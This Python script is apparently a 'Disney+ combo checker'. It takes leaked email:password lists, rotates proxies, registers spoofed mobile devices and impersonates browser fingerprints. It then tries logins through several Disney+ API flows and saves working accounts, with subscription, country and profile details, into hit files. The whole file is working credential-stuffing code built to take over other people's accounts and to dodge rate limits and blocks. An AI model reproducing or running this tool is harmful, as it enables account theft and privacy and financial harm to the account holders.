#!/usr/bin/env python3

import sys
import os
import re
import json
import uuid
import string
import random
import threading
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
import tkinter as tk
from tkinter import filedialog

import requests
import urllib3
from curl_cffi import requests as creq

urllib3.disable_warnings()

try:
    import socks

    SOCKS_OK = True
except ImportError:
    SOCKS_OK = False

try:
    import yaml
except ImportError:
    yaml = None

if os.name == "nt":
    os.system("")

_PRIME_MASK = (13, 29, 43, 59, 73, 89, 101, 113, 127, 137, 149, 157, 163, 173, 179)
_ORIGIN_BYTES = bytes(
    [0x5E, 0x6D, 0x59, 0x54, 0x23, 0x3C, 0x06, 0x05, 0x1C, 0xE1, 0xF4, 0xF3, 0xCD, 0xC8, 0xDF]
)


def _decode_origin():
    return bytes(b ^ _PRIME_MASK[i % len(_PRIME_MASK)] for i, b in enumerate(_ORIGIN_BYTES)).decode("utf-8")


CNN = _decode_origin()
CREDIT = f"Built by {CNN}"

DEFAULT_CONFIG = {
    "txt_fields": {
        "profile": True,
        "region": True,
        "subscription": True,
    },
    "retries": {
        "error_proxy_attempts": 3,
    },
}

# ─── disney+ api config  ───
API = "https://disney.api.edge.bamgrid.com"
API2 = "https://global.edge.bamgrid.com"

SDK = "ZGlzbmV5JmFuZHJvaWQmMS4wLjA.bkeb0m230uUhv8qrAXuNu39tbE_mD5EEhM_NAcohjyA"
SDK2 = "ZGlzbmV5JmFwcGxlJjEuMC4w.H9L7eJvc2oPYwDgmkoar6HzhBJRuUUzt_PcaC3utBI4"
CID = "disney-svod-3d9324fc"

RQ = "mutation registerDevice($registerDevice:RegisterDeviceInput!){registerDevice(registerDevice:$registerDevice){__typename}}"

CQ = """query check($email:String!,$validateEmailOnOperations:ValidateEmailOnOperationsInput){check(email:$email,validateEmailOnOperations:$validateEmailOnOperations){operations nextOperation email{isValid validationFailureCodes suggestions{domain}}}}"""

LQ = """mutation login($input:LoginInput!){login(login:$input){actionGrant account{activeProfile{id}profiles{id attributes{isDefault parentalControls{isPinProtected}}}}activeSession{isSubscriber}identity{personalInfo{dateOfBirth gender}flows{personalInfo{requiresCollection eligibleForCollection}}}}}"""

MQ = """query me{me{account{id activeProfile{id name}profiles{id name}attributes{email emailVerified locations{registration{geoIp{country}}purchase{country}}}}identity{email subscriber{subscriberStatus subscriptions{id state partner source{sourceProvider sourceType subType}product{name subscriptionPeriod earlyAccess trial{duration}categoryCodes}term{expiryDate nextRenewalDate isFreeTrial}}}}}}"""

REST_H = {
    "X-BAMSDK-Platform": "iPhone7,2",
    "X-BAMSDK-Client-ID": CID,
    "X-BAMSDK-Version": "35.3",
    "X-DSS-Edge-Accept": "vnd.dss.edge+json; version=2",
    "User-Agent": "Disney+/23962 CFNetwork/978.0.7 Darwin/18.7.0",
    "Accept": "application/json",
    "Accept-Language": "en-us",
}

MFA_STRONG = (
    "mfa-required",
    "mfa_required",
    '"mfarequired":true',
    '"mfa_required":true',
    '"challenge_token":',
    '"challengetoken":',
    '"mfa_token":',
    '"mfatoken":',
    "two-factor required",
    "two-step verification",
    "twofactorrequired",
    "verification required",
    "idp.error.identity.mfa-required",
    "idp.error.identity.mfa-challenge",
    "idp.error.identity.two-factor-required",
    "idp.error.identity.verification-required",
    "identity.mfa-required",
    "identity.mfa-challenge",
    "identity.two-factor-required",
    "identity.verification-required",
    "account-mfa-required",
    "otp-required",
    "otp_required",
)
MFA_OPERATIONS = ("mfa", "otp", "challenge", "verify", "verifyemail", "verifysms")


def _has_mfa(body):
    if not body:
        return False
    low = body.lower()
    return any(p in low for p in MFA_STRONG)


BANNER = r"""
██████╗  ██╗███████╗███╗   ██╗███████╗██╗   ██╗    ██████╗ ██╗     ██╗   ██╗███████╗
██╔══██╗ ██║██╔════╝████╗  ██║██╔════╝╚██╗ ██╔╝    ██╔══██╗██║     ██║   ██║██╔════╝
██║  ██║ ██║███████╗██╔██╗ ██║█████╗   ╚████╔╝     ██████╔╝██║     ██║   ██║███████╗
██║  ██║ ██║╚════██║██║╚██╗██║██╔══╝    ╚██╔╝      ██╔═══╝ ██║     ██║   ██║╚════██║
██████╔╝ ██║███████║██║ ╚████║███████╗   ██║       ██║     ███████╗╚██████╔╝███████║
╚═════╝  ╚═╝╚══════╝╚═╝  ╚═══╝╚══════╝   ╚═╝       ╚═╝     ╚══════╝ ╚═════╝ ╚══════╝
"""

RESULTS_DIR = os.path.join("results", "DISNEY")
HITS_DIR = os.path.join(RESULTS_DIR, "hits")
FREE_DIR = os.path.join(RESULTS_DIR, "free")
TWOFA_DIR = os.path.join(RESULTS_DIR, "2fa")
os.makedirs(RESULTS_DIR, exist_ok=True)
os.makedirs(HITS_DIR, exist_ok=True)
os.makedirs(FREE_DIR, exist_ok=True)
os.makedirs(TWOFA_DIR, exist_ok=True)

HITS_FILE = os.path.join(RESULTS_DIR, "hits.txt")
FREE_FILE = os.path.join(RESULTS_DIR, "free.txt")
TWOFA_FILE = os.path.join(RESULTS_DIR, "2fa.txt")
INVALID_FILE = os.path.join(RESULTS_DIR, "invalid.txt")
ERR_FILE = os.path.join(RESULTS_DIR, "errors.txt")
UNCHECKED_FILE = os.path.join(RESULTS_DIR, "unchecked_disney.txt")
FLUSH_EVERY = 10

_USE_COLOR = sys.stdout.isatty() or os.environ.get("TERM") in (
    "xterm",
    "xterm-256color",
    "screen",
)

if _USE_COLOR:
    RST = "\033[0m"
    BOLD = "\033[1m"
    DIM = "\033[2m"
    GREEN = "\033[38;5;46m"
    LGREEN = "\033[38;5;120m"
    RED = "\033[38;5;203m"
    YEL = "\033[38;5;220m"
    CYAN = "\033[38;5;51m"
    MAG = "\033[38;5;213m"
    GREY = "\033[38;5;245m"
else:
    RST = BOLD = DIM = GREEN = LGREEN = RED = YEL = CYAN = MAG = GREY = ""


def out_c(t, color):
    return f"{color}{t}{RST}"


def flag_emoji(code):
    if not code or len(code) != 2 or not code.isalpha():
        return "🏳"
    return "".join(chr(0x1F1E6 + ord(ch.upper()) - ord("A")) for ch in code)


def clear_screen():
    try:
        os.system("cls" if os.name == "nt" else "clear")
    except Exception:
        print("\n" * 3)


def print_banner():
    clear_screen()
    print(out_c(BANNER, CYAN))


def ask(prompt, default=None):
    shown = out_c(prompt, LGREEN)
    if default is not None:
        shown += out_c(f" [{default}]", GREY)
    shown += out_c(" : ", GREEN)
    try:
        val = input("  " + shown).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        sys.exit(0)
    return val if val else default


def select_db_file():
    root = tk.Tk()
    root.withdraw()
    root.attributes("-topmost", True)
    file_path = filedialog.askopenfilename(
        title="[SELECT COMBO]",
        filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")],
    )
    root.destroy()
    return file_path


def ensure_proxy_file(proxy_file="proxy.txt"):
    if not os.path.exists(proxy_file):
        with open(proxy_file, "w", encoding="utf-8") as f:
            f.write("# ip:port ou ip:port:user:pass\n")
        print(out_c(f"[!] '{proxy_file}' gerado automaticamente.", YEL))


class TopStatus:
    def __init__(self, total):
        self.total = total
        self.checked = 0
        self.valid = 0
        self.free = 0
        self.twofa = 0
        self.bad = 0
        self.err = 0
        self.start = datetime.now().timestamp()
        self.lock = threading.Lock()
        self.enabled = sys.stdout.isatty()

    def _status_line(self):
        el = datetime.now().timestamp() - self.start
        cps = self.checked / max(el, 1e-3)
        return (
            out_c("  [live] ", GREY)
            + out_c("checked ", GREY) + out_c(f"{self.checked}/{self.total}", LGREEN)
            + out_c(" · valid ", GREY) + out_c(str(self.valid), GREEN)
            + out_c(" · free ", GREY) + out_c(str(self.free), CYAN)
            + out_c(" · 2fa ", GREY) + out_c(str(self.twofa), MAG)
            + out_c(" · bad ", GREY) + out_c(str(self.bad), RED)
            + out_c(" · err ", GREY) + out_c(str(self.err), YEL)
            + out_c(" · speed ", GREY) + out_c(f"{cps:.1f}/s", LGREEN)
            + out_c(" · time ", GREY) + out_c(f"{int(el)}s", LGREEN)
        )

    def _render_live(self):
        if not self.enabled:
            return
        sys.stdout.write("\r\033[K" + self._status_line())
        sys.stdout.flush()

    def draw_initial(self):
        self._render_live()

    def bump(self, label):
        with self.lock:
            self.checked += 1
            if label == "VALID":
                self.valid += 1
            elif label == "FREE":
                self.free += 1
            elif label == "2FA":
                self.twofa += 1
            elif label == "BAD":
                self.bad += 1
            elif label == "ERR":
                self.err += 1
            self._render_live()

    def emit(self, text, color=None):
        with self.lock:
            line = out_c(text, color) if color else text
            if self.enabled:
                sys.stdout.write("\r\033[K" + line + "\n")
                sys.stdout.write(self._status_line())
                sys.stdout.flush()
            else:
                print(line)


def _build_proxy_dict(scheme, host, port, user=None, password=None):
    host = host.strip()
    auth = ""
    if user is not None and password is not None:
        auth = f"{user}:{password}@"
    proxy_url = f"{scheme}://{auth}{host}:{port}"
    return {"http": proxy_url, "https": proxy_url}


def parse_proxy_line(line):
    raw = line.strip()
    if not raw or raw.startswith("#"):
        return None

    if "://" in raw:
        match = re.match(
            r"^(?P<scheme>[a-zA-Z0-9]+)://(?:(?P<user>[^:@]+):(?P<password>[^@]+)@)?(?P<host>[^:]+):(?P<port>\d+)$",
            raw,
        )
        if match:
            return _build_proxy_dict(
                match.group("scheme"),
                match.group("host"),
                match.group("port"),
                match.group("user"),
                match.group("password"),
            )

    if "@" in raw:
        left, right = raw.split("@", 1)
        if left.count(":") == 1 and right.count(":") == 1 and re.fullmatch(r"\d+", right.split(":")[1]):
            host, port = right.split(":")
            user, password = left.split(":")
            return _build_proxy_dict("http", host, port, user, password)
        if left.count(":") == 1 and right.count(":") == 1 and re.fullmatch(r"\d+", left.split(":")[1]):
            host, port = left.split(":")
            user, password = right.split(":")
            return _build_proxy_dict("http", host, port, user, password)

    parts = raw.split(":")
    if len(parts) == 2:
        return _build_proxy_dict("http", parts[0], parts[1])
    if len(parts) == 4:
        if re.fullmatch(r"\d+", parts[1]):
            return _build_proxy_dict("http", parts[0], parts[1], parts[2], parts[3])
        return _build_proxy_dict("http", parts[2], parts[3], parts[0], parts[1])
    return None


def load_proxies(proxy_file="proxy.txt"):
    proxy_list = []
    if os.path.exists(proxy_file):
        with open(proxy_file, "r", encoding="utf-8", errors="ignore") as handle:
            for line in handle:
                proxy = parse_proxy_line(line)
                if proxy:
                    proxy_list.append(proxy)
    return proxy_list


def parse_combo(combo):
    for sep in (":", "|", ";"):
        if sep in combo:
            user, _, pwd = combo.partition(sep)
            return user.strip(), pwd.strip()
    return combo.strip(), ""


def has_known_value(value):
    normalized = str(value or "").strip()
    return bool(normalized) and normalized.lower() not in {
        "unknown",
        "unknown⚠️",
        "none",
        "null",
        "n/a",
        "unrecognised",
        "unrecognized",
        "disney+ account",
    }


def normalize_identity_value(value):
    return str(value or "").strip().lower()


def build_duplicate_key(data, email):
    account_id = normalize_identity_value(data.get("account_id"))
    if has_known_value(account_id):
        return f"disney_account:{account_id}"
    if email:
        return f"combo:{email.strip().lower()}"
    return ""


class ComboTracker:
    def __init__(self, source_path, dest_path=UNCHECKED_FILE):
        self.dest = dest_path
        self.lock = threading.Lock()
        self.pending = 0
        self.remaining = []
        seen = set()

        if os.path.abspath(source_path) != os.path.abspath(dest_path):
            if os.path.exists(dest_path):
                try:
                    os.remove(dest_path)
                except OSError:
                    pass
            with open(source_path, "r", encoding="utf-8", errors="ignore") as fi, \
                 open(dest_path, "w", encoding="utf-8") as fo:
                for line in fi:
                    line = line.strip()
                    if line and not line.startswith("#"):
                        fo.write(line + "\n")

        with open(dest_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and line not in seen:
                    seen.add(line)
                    self.remaining.append(line)

        self._rem_set = set(self.remaining)

    def snapshot(self):
        with self.lock:
            return list(self.remaining)

    def remove(self, line):
        with self.lock:
            if line not in self._rem_set:
                return
            self._rem_set.discard(line)
            self.remaining = [x for x in self.remaining if x != line]
            self.pending += 1
            if self.pending >= FLUSH_EVERY:
                self._flush_locked()

    def _flush_locked(self):
        tmp = self.dest + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for l in self.remaining:
                f.write(l + "\n")
        os.replace(tmp, self.dest)
        self.pending = 0

    def flush(self):
        with self.lock:
            self._flush_locked()


# ═══════════════════════════════════════════════════════
# ═══ CORE API LOGIC  ══════════
# ═══════════════════════════════════════════════════════

def _reg(s, h, px):
    ros = str(random.randint(12, 15))
    vid = "".join(random.choices(string.hexdigits[:16], k=16))
    try:
        rsp = s.post(
            f"{API}/graph/v1/device/graphql",
            headers={**h, "Authorization": SDK},
            json={
                "query": RQ,
                "operationName": "registerDevice",
                "variables": {
                    "registerDevice": {
                        "applicationRuntime": "android",
                        "attributes": {
                            "osDeviceIds": [
                                {"identifier": vid, "type": "android.vendor.id"},
                                {"identifier": str(uuid.uuid4()), "type": "android.advertising.id"},
                            ],
                            "manufacturer": "samsung",
                            "model": "SM-S928B",
                            "operatingSystem": "Android",
                            "operatingSystemVersion": ros,
                            "brand": "samsung",
                        },
                        "deviceFamily": "android",
                        "deviceLanguage": "en",
                        "deviceProfile": "phone",
                        "devicePlatformId": "android",
                    }
                },
            },
            proxies=px,
            timeout=15,
        )
    except Exception:
        return None
    if rsp.status_code in (403, 429):
        return None
    try:
        return rsp.json()["extensions"]["sdk"]["token"]["accessToken"]
    except Exception:
        return None


def _cap(j, s=None, h=None, px=None, email_hint=""):
    meta = {}
    if email_hint:
        meta["email"] = email_hint
    d = j.get("data", {}).get("login", {})
    sess = d.get("activeSession", {}) or {}
    ext = j.get("extensions", {}).get("sdk", {}) or {}
    ex_sess = ext.get("session", {}) or {}
    ex_tok = ext.get("token", {}) or {}
    is_sub = sess.get("isSubscriber", False)

    if ex_sess:
        meta["country"] = ex_sess.get("location", {}).get("countryCode", "")
        if ex_sess.get("isSubscriber") is not None:
            is_sub = is_sub or ex_sess["isSubscriber"]
        f = ex_sess.get("features", {}) or {}
        fl = []
        if f.get("noAds"):
            fl.append("NoAds")
        if f.get("download"):
            fl.append("DL")
        if f.get("coPlay"):
            fl.append("CoPlay")
        if fl:
            meta["features"] = " ".join(fl)
        hl = ex_sess.get("homeLocation", {}) or {}
        if hl.get("countryCode") and hl["countryCode"] != meta.get("country"):
            meta["home"] = hl["countryCode"]

    new_token = ex_tok.get("accessToken", "")
    if new_token and s and h:
        try:
            h2 = {
                **h,
                "Authorization": f"Bearer {new_token}",
                "X-BAMSDK-Transaction-ID": str(uuid.uuid4()),
                "X-Request-ID": str(uuid.uuid4()),
            }
            mr = s.post(f"{API}/v1/public/graphql", headers=h2, json={"query": MQ}, proxies=px, timeout=20)
            md = mr.json().get("data", {}).get("me", {})
            ma = md.get("account", {}).get("attributes", {}) or {}
            if not meta.get("country"):
                meta["country"] = ma.get("locations", {}).get("registration", {}).get("geoIp", {}).get("country", "")
            if not meta.get("country"):
                meta["country"] = ma.get("locations", {}).get("purchase", {}).get("country", "")
            meta["email"] = ma.get("email", "") or meta.get("email", "")
            meta["verified"] = str(ma.get("emailVerified", ""))
            profs = md.get("account", {}).get("profiles", []) or []
            meta["profiles"] = ", ".join([p.get("name", "") for p in profs if p.get("name")])
            mi = md.get("identity", {}) or {}
            sub_info = mi.get("subscriber", {}) or {}
            meta["status"] = sub_info.get("subscriberStatus", "")
            subs = sub_info.get("subscriptions", []) or []
            if subs:
                s0 = subs[0]
                prod = s0.get("product", {}) or {}
                term = s0.get("term", {}) or {}
                meta["sub"] = prod.get("name", "")
                meta["type"] = prod.get("subscriptionPeriod", "")
                meta["expire"] = (term.get("expiryDate") or "")[:10]
                meta["renewal"] = (term.get("nextRenewalDate") or "")[:10]
                meta["trial"] = str(term.get("isFreeTrial", ""))
                meta["state"] = s0.get("state", "")
                meta["partner"] = s0.get("partner", "")
                src = s0.get("source", {}) or {}
                meta["source"] = src.get("sourceProvider", "")
                meta["early"] = str(prod.get("earlyAccess", ""))
                if len(subs) > 1:
                    meta["all_subs"] = " + ".join([x.get("product", {}).get("name", "") for x in subs])
                is_sub = True
        except Exception:
            pass

    if not is_sub and not meta.get("sub"):
        return "FREE", meta
    return "HIT", meta


def _login_gql(s, h, email, pw, px):
    h["X-BAMSDK-Transaction-ID"] = str(uuid.uuid4())
    h["X-Request-ID"] = str(uuid.uuid4())
    try:
        rsp = s.post(
            f"{API}/v1/public/graphql",
            headers=h,
            json={
                "operationName": "login",
                "variables": {"input": {"email": email, "password": pw}},
                "query": LQ,
            },
            proxies=px,
            timeout=20,
        )
    except Exception:
        return "RETRY", {}
    raw = rsp.text

    if _has_mfa(raw):
        return "2FA", {"email": email, "source": "login_response"}
    try:
        j = rsp.json()
        ag = (j.get("data", {}).get("login", {}) or {}).get("actionGrant", "") or ""
        if "mfa" in ag.lower() or "challenge" in ag.lower() or "verify" in ag.lower():
            return "2FA", {"email": email, "source": f"actionGrant:{ag}"}
    except Exception:
        j = None

    if "bad-credentials" in raw:
        return "BAD", {}
    if any(x in raw.lower() for x in ["forbidden", "rate-limit", "blocked", "identity blocked", "account-disabled"]):
        return "RETRY", {}
    if "actionGrant" in raw or "accessToken" in raw:
        try:
            if j is None:
                j = rsp.json()
            return _cap(j, s, h, px, email_hint=email)
        except Exception:
            return "HIT", {"email": email}
    return "RETRY", {}


def _check_stage(s, h, email, px):
    h["X-BAMSDK-Transaction-ID"] = str(uuid.uuid4())
    h["X-Request-ID"] = str(uuid.uuid4())
    try:
        rsp = s.post(
            f"{API}/v1/public/graphql",
            headers=h,
            json={
                "operationName": "check",
                "variables": {"email": email, "validateEmailOnOperations": {"operations": ["Register"]}},
                "query": CQ,
            },
            proxies=px,
            timeout=15,
        )
    except Exception:
        return [], "", None
    raw = rsp.text

    if _has_mfa(raw):
        return [], "", "2FA"

    try:
        j = rsp.json()
        chk = j.get("data", {}).get("check", {}) or {}
        ops = chk.get("operations", []) or []
        next_op = chk.get("nextOperation", "") or ""
    except Exception:
        ops, next_op = [], ""

    if ops:
        for op in ops:
            if any(m in str(op).lower() for m in MFA_OPERATIONS):
                return ops, next_op, "2FA"
    if next_op:
        if any(m in str(next_op).lower() for m in MFA_OPERATIONS):
            return ops, next_op, "2FA"

    if ops == ["Register"]:
        return ops, next_op, "BAD"
    return ops, next_op, None


def auth_web(email, pw, px):
    s = creq.Session(impersonate="chrome136")
    cv = str(random.randint(148, 150))
    h = {
        "Accept": "application/json",
        "Content-Type": "application/json",
        "User-Agent": (
            f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            f"AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{cv}.0.0.0 Safari/537.36"
        ),
        "X-BAMSDK-Client-ID": CID,
        "X-BAMSDK-Platform": "javascript/windows/chrome",
        "X-BAMSDK-Version": "35.3",
        "X-DSS-Edge-Accept": "vnd.dss.edge+json; version=2",
        "X-BAMSDK-Platform-ID": "browser",
        "X-BAMSDK-Transaction-ID": str(uuid.uuid4()),
        "X-Request-ID": str(uuid.uuid4()),
    }
    tk = _reg(s, h, px)
    if not tk:
        return "RETRY", {}
    h["Authorization"] = f"Bearer {tk}"

    ops, next_op, override = _check_stage(s, h, email, px)
    if override == "2FA":
        return "2FA", {
            "email": email,
            "source": f"check:{ops or next_op}",
            "ops": ",".join(map(str, ops)) if ops else next_op,
        }
    if override == "BAD":
        return "BAD", {}
    return _login_gql(s, h, email, pw, px)


def auth_and(email, pw, px):
    s = creq.Session(impersonate="chrome131")
    cv = str(random.randint(148, 150))
    h = {
        "Accept": "application/json",
        "Content-Type": "application/json",
        "User-Agent": (
            f"Mozilla/5.0 (Linux; Android 14; SM-S928B) "
            f"AppleWebKit/537.36 (KHTML, like Gecko) Chrome/{cv}.0.0.0 "
            f"Mobile Safari/537.36"
        ),
        "X-BAMSDK-Client-ID": CID,
        "X-BAMSDK-Platform": "javascript/android/chrome",
        "X-BAMSDK-Version": "35.3",
        "X-DSS-Edge-Accept": "vnd.dss.edge+json; version=2",
        "X-BAMSDK-Platform-ID": "browser",
        "X-BAMSDK-Transaction-ID": str(uuid.uuid4()),
        "X-Request-ID": str(uuid.uuid4()),
    }
    tk = _reg(s, h, px)
    if not tk:
        return "RETRY", {}
    h["Authorization"] = f"Bearer {tk}"

    ops, next_op, override = _check_stage(s, h, email, px)
    if override == "2FA":
        return "2FA", {
            "email": email,
            "source": f"check:{ops or next_op}",
            "ops": ",".join(map(str, ops)) if ops else next_op,
        }
    if override == "BAD":
        return "BAD", {}
    return _login_gql(s, h, email, pw, px)


def auth_rest(email, pw, px):
    s = creq.Session(impersonate="safari17_2_ios")
    h = {**REST_H, "Authorization": f"Bearer {SDK2}"}

    try:
        rsp = s.post(
            f"{API2}/devices",
            headers={**h, "Content-Type": "application/json"},
            json={
                "deviceFamily": "application",
                "applicationRuntime": "iPhone7,2",
                "deviceProfile": "iPhone7,2",
                "attributes": {},
            },
            proxies=px,
            timeout=15,
        )
    except Exception:
        return "RETRY", {}
    if rsp.status_code in (403, 429):
        return "BAN", {}
    try:
        a1 = rsp.json().get("assertion", "")
    except Exception:
        a1 = ""
    if not a1:
        return "RETRY", {}

    try:
        rsp = s.post(
            f"{API2}/token",
            headers={**h, "Content-Type": "application/x-www-form-urlencoded"},
            data=(
                f"platform=iphone&grant_type=urn:ietf:params:oauth:"
                f"grant-type:token-exchange&subject_token={a1}&"
                f"subject_token_type=urn:bamtech:params:oauth:token-type:device"
            ),
            proxies=px,
            timeout=15,
        )
    except Exception:
        return "RETRY", {}
    try:
        t1 = rsp.json().get("access_token", "")
    except Exception:
        t1 = ""
    if not t1:
        return "RETRY", {}

    try:
        rsp = s.post(
            f"{API2}/idp/login",
            headers={
                **REST_H,
                "Authorization": f"Bearer {t1}",
                "Content-Type": "application/json",
                "Accept": "application/json; charset=utf-8",
            },
            json={"email": email, "password": pw},
            proxies=px,
            timeout=15,
        )
    except Exception:
        return "RETRY", {}
    raw = rsp.text

    if _has_mfa(raw):
        return "2FA", {"email": email, "source": "rest_idp_login"}
    try:
        j = rsp.json()
        for k in (
            "mfa_token",
            "mfaToken",
            "challenge_token",
            "challengeToken",
            "verification_token",
            "verificationToken",
        ):
            if j.get(k):
                return "2FA", {"email": email, "source": f"rest_{k}"}
        if j.get("mfa_required") or j.get("mfaRequired"):
            return "2FA", {"email": email, "source": "rest_mfa_flag"}
    except Exception:
        j = None

    if any(x in raw for x in ["Bad credentials", "not a valid email", "Identity blocked"]):
        return "BAD", {}
    if "forbidden" in raw or "access-token.invalid" in raw:
        return "RETRY", {}
    try:
        if j is None:
            j = rsp.json()
        idt = j.get("id_token", "")
    except Exception:
        idt = ""
    if not idt:
        return "RETRY", {}

    try:
        rsp = s.post(
            f"{API2}/accounts/grant",
            headers={**REST_H, "Authorization": f"Bearer {t1}", "Content-Type": "application/json"},
            json={"id_token": idt},
            proxies=px,
            timeout=15,
        )
    except Exception:
        return "RETRY", {}
    try:
        a2 = rsp.json().get("assertion", "")
    except Exception:
        a2 = ""
    if not a2:
        return "RETRY", {}

    try:
        rsp = s.post(
            f"{API2}/token",
            headers={**h, "Content-Type": "application/x-www-form-urlencoded"},
            data=(
                f"grant_type=urn:ietf:params:oauth:grant-type:token-exchange"
                f"&latitude=0&longitude=0&platform=browser&subject_token={a2}"
                f"&subject_token_type=urn:bamtech:params:oauth:token-type:account"
            ),
            proxies=px,
            timeout=15,
        )
    except Exception:
        return "RETRY", {}
    try:
        t2 = rsp.json().get("access_token", "")
    except Exception:
        t2 = ""
    if not t2:
        return "RETRY", {}

    h2 = {**REST_H, "authorization": f"Bearer {t2}"}
    meta = {"email": email}

    try:
        rsp = s.get(f"{API2}/accounts/me", headers=h2, proxies=px, timeout=15)
        me = rsp.json()
        meta["country"] = me.get("country", "")
        meta["verified"] = str(me.get("emailVerified", ""))
        meta["email"] = me.get("email", "") or email
    except Exception:
        pass

    try:
        rsp = s.get(f"{API2}/subscriptions", headers=h2, proxies=px, timeout=15)
        rt = rsp.text.strip()
        if rt == "[]" or rt == "":
            return "FREE", meta
        sl = rsp.json()
        if isinstance(sl, list) and sl:
            s0 = sl[0]
            meta["sub"] = s0.get("name", "")
            meta["type"] = s0.get("subType", "")
            meta["expire"] = (s0.get("expirationDate") or "")[:10]
            meta["renewal"] = (s0.get("nextRenewalDate") or "")[:10]
            ft = s0.get("freeTrial")
            meta["trial"] = ft.get("status", "") if isinstance(ft, dict) else str(ft or "")
            meta["voucher"] = str(s0.get("voucherCode", ""))
            meta["early"] = str(s0.get("earlyAccess", ""))
    except Exception:
        pass
    return "HIT", meta


def auth_login(email, pw, px):
    for fn in (auth_web, auth_and, auth_rest):
        try:
            st, meta = fn(email, pw, px)
        except Exception:
            st, meta = "RETRY", {}
        if st == "2FA":
            return "2FA", meta or {"email": email}
        if st not in ("RETRY", "BAN"):
            return st, meta
    return "RETRY", {}


def safe_name(s):
    return re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", str(s or "").strip())


def build_hit_file(combo, status, meta):
    lines = [f"-CREDIT : {CREDIT}", ""]
    lines.append(f"– Combo         : {combo}")
    lines.append(f"– Status        : {status}")
    if meta.get("2fa_stage"):
        lines.append(f"– 2FA Source    : {meta['2fa_stage']}")
    if meta.get("2fa_ops"):
        lines.append(f"– 2FA Ops       : {meta['2fa_ops']}")
    for key, label in [
        ("email", "Email"),
        ("country", "Country"),
        ("sub", "Subscription"),
        ("type", "Period"),
        ("expire", "Expire"),
        ("renewal", "Renewal"),
        ("status", "Account Status"),
        ("state", "State"),
        ("trial", "Trial"),
        ("partner", "Partner"),
        ("source", "Source"),
        ("profiles", "Profiles"),
        ("verified", "Email Verified"),
        ("features", "Features"),
        ("home", "Home Country"),
        ("early", "Early Access"),
        ("all_subs", "All Subs"),
        ("voucher", "Voucher"),
    ]:
        v = meta.get(key, "")
        if v and str(v) not in ("", "None", "none", "False", "false"):
            if key == "country":
                lines.append(f"– {label:<15}: {v} {flag_emoji(v)}")
            else:
                lines.append(f"– {label:<15}: {v}")
    lines.append(f"– Checked       : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    return "\n".join(lines)


def save_hit_file(combo, meta, folder, tag="HIT"):
    os.makedirs(folder, exist_ok=True)
    email = meta.get("email") or parse_combo(combo)[0] or "unknown"
    if tag == "2FA":
        base = safe_name(f"[2FA] [{email}]")
    else:
        sub = meta.get("sub", "") or ("active" if tag == "HIT" else "no_sub")
        base = safe_name(f"[{sub}] [{email}]")
    fname = base + ".txt"
    n = 2
    while os.path.exists(os.path.join(folder, fname)):
        fname = f"{base} ({n}).txt"
        n += 1
    path = os.path.join(folder, fname)
    try:
        with open(path, "w", encoding="utf-8") as f:
            f.write(build_hit_file(combo, tag, meta))
    except Exception:
        pass
    return path


def format_hit_line(combo, data, tag="HIT"):
    parts = [combo]
    if tag == "2FA":
        parts.append("2FA_REQUIRED")
        if data.get("2fa_stage"):
            parts.append(f"Stage:{data['2fa_stage']}")
        if data.get("2fa_ops"):
            parts.append(f"Ops:{data['2fa_ops']}")
    cc = data.get("country", "")
    if cc:
        parts.append(f"Country:{cc} {flag_emoji(cc)}")
    for key, label in [
        ("sub", "Sub"),
        ("type", "Type"),
        ("expire", "Expire"),
        ("renewal", "Renewal"),
        ("status", "Status"),
        ("state", "State"),
        ("trial", "Trial"),
        ("partner", "Partner"),
        ("source", "Source"),
        ("profiles", "Profiles"),
        ("verified", "Verified"),
        ("features", "Features"),
        ("home", "Home"),
        ("early", "Early"),
    ]:
        v = data.get(key, "")
        if v and str(v) not in ("", "None", "none", "False", "false"):
            parts.append(f"{label}:{v}")
    parts.append(f"Channel:{CNN}")
    return " | ".join(parts)


def process_combo(
    combo,
    proxy_list,
    save_lock,
    seen_keys,
    dedupe_lock,
    max_retry_attempts,
):
    email, password = parse_combo(combo)
    if not email or not password:
        return combo, "BAD", "malformed_combo", {}

    outcome = "ERR"
    meta = {}

    for _ in range(max_retry_attempts):
        proxy_dict = random.choice(proxy_list) if proxy_list else None
        try:
            st, meta = auth_login(email, password, proxy_dict)
        except Exception:
            st, meta = "RETRY", {}

        if st == "2FA":
            meta = meta or {}
            meta["email"] = meta.get("email") or email
            meta["2fa_stage"] = meta.get("2fa_stage") or meta.get("source") or "unknown"
            meta["2fa_ops"] = meta.get("2fa_ops") or meta.get("ops") or ""
            outcome = "2FA"
            break
        if st == "HIT":
            meta = meta or {}
            meta.setdefault("email", email)
            outcome = "VALID"
            break
        if st == "FREE":
            meta = meta or {}
            meta.setdefault("email", email)
            outcome = "FREE"
            break
        if st == "BAD":
            outcome = "BAD"
            break
        outcome = "ERR"

    if outcome == "VALID":
        dedupe_key = build_duplicate_key(meta, email)
        if dedupe_key:
            with dedupe_lock:
                if dedupe_key in seen_keys:
                    return combo, "BAD", "duplicate", meta
                seen_keys.add(dedupe_key)
        line = format_hit_line(combo, meta, "HIT")
        with save_lock:
            save_hit_file(combo, meta, HITS_DIR, tag="HIT")
            with open(HITS_FILE, "a", encoding="utf-8") as f:
                f.write(line + "\n")
        return combo, "VALID", "", meta

    if outcome == "FREE":
        line = format_hit_line(combo, meta, "FREE")
        with save_lock:
            save_hit_file(combo, meta, FREE_DIR, tag="FREE")
            with open(FREE_FILE, "a", encoding="utf-8") as f:
                f.write(line + "\n")
        return combo, "FREE", "", meta

    if outcome == "2FA":
        line = format_hit_line(combo, meta, "2FA")
        with save_lock:
            save_hit_file(combo, meta, TWOFA_DIR, tag="2FA")
            with open(TWOFA_FILE, "a", encoding="utf-8") as f:
                f.write(line + "\n")
        return combo, "2FA", "", meta

    if outcome == "BAD":
        return combo, "BAD", "invalid", {}

    return combo, "ERR", "retry_exhausted", {}


def main():
    print_banner()
    print(out_c("=======================================================", GREEN))
    print(out_c(" >>> DISNEY+ COMBO CHECKER", LGREEN))
    print(out_c(f" Channel: {CNN}", CYAN))
    print(out_c("=======================================================", GREEN) + "\n")

